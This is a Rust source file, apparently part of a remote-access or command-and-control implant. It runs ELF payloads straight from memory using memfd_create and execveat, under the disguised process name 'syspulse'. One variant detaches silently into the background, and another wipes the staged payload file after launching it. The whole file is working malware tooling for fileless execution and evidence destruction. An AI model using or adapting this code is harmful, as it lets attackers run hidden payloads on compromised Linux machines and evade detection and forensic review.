// src/agent/memfd.rs
// In-memory ELF execution for linux agents: memfd_create + write + execveat.
// Deliberately NOT part of the dep-gated injection machinery - it is two raw
// syscalls and must be available in every linux build (store-and-pass edges
// run tools without ever touching disk).

#![cfg(target_os = "linux")]

use libc::{c_void, O_RDWR};
use std::ptr;

pub unsafe fn memfd_exec(elf: &[u8], argv: &[String]) -> Result<String, String> {
    if elf.is_empty() { return Err("Empty payload".into()); }
    if elf.len() < 4 || &elf[0..4] != b"\x7fELF" { return Err("Not an ELF".into()); }
    let name = b"syspulse\x00";
    let fd = libc::syscall(libc::SYS_memfd_create, name.as_ptr(), 0i32);
    if fd < 0 { return Err(format!("memfd_create failed: {}", std::io::Error::last_os_error())); }
    let mut off: isize = 0;
    while off < elf.len() as isize {
        let n = libc::write(fd as i32, elf.as_ptr().offset(off) as *const c_void, (elf.len() as isize - off) as usize);
        if n <= 0 { return Err(format!("memfd write failed: {}", std::io::Error::last_os_error())); }
        off += n;
    }
    let a0 = std::ffi::CString::new(if argv.is_empty() { "syspulse".to_string() } else { argv[0].clone() })
        .map_err(|e| e.to_string())?;
    let mut keep = Vec::new();
    let mut c_argv: Vec<*const u8> = vec![a0.as_ptr() as *const u8];
    for a in argv.iter().skip(1) {
        let ca = std::ffi::CString::new(a.clone()).map_err(|e| e.to_string())?;
        c_argv.push(ca.as_ptr() as *const u8);
        keep.push(ca);
    }
    c_argv.push(ptr::null());
    let envp: [*const u8; 1] = [ptr::null()];
    let empty = b"\x00";
    let rc = libc::syscall(libc::SYS_execveat, fd as i32, empty.as_ptr(), c_argv.as_ptr(), envp.as_ptr(), 0x1000i32);
    if rc < 0 { return Err(format!("execveat failed: {}", std::io::Error::last_os_error())); }
    Ok("OK".into())
}

pub unsafe fn memfd_exec_bg(elf: &[u8], argv: &[String]) -> Result<String, String> {
    let pid = libc::fork();
    if pid < 0 { return Err(format!("fork failed: {}", std::io::Error::last_os_error())); }
    if pid == 0 {
        let devnull = b"/dev/null\x00";
        let fd = libc::open(devnull.as_ptr() as *const i8, O_RDWR);
        if fd >= 0 { libc::dup2(fd, 0); libc::dup2(fd, 1); libc::dup2(fd, 2); }
        let _ = libc::setsid();
        let _ = memfd_exec(elf, argv);
        libc::_exit(127);
    }
    Ok(format!("pid {}", pid))
}


/// Read an ELF from a file, execute it from a memfd (no disk-resident
/// execution), then securely erase the file. Used by the mem_exec arsenal
/// flow so payload bytes never round-trip through the panel.
pub unsafe fn memfd_exec_file(path: &str, argv: &[String]) -> Result<String, String> {
    let data = std::fs::read(path).map_err(|e| format!("read {}: {}", path, e))?;
    let r = memfd_exec_bg(&data, argv);
    // burn the staging file regardless of exec outcome
    let _ = crate::agent::scripting::fs_wipe(path);
    r
}
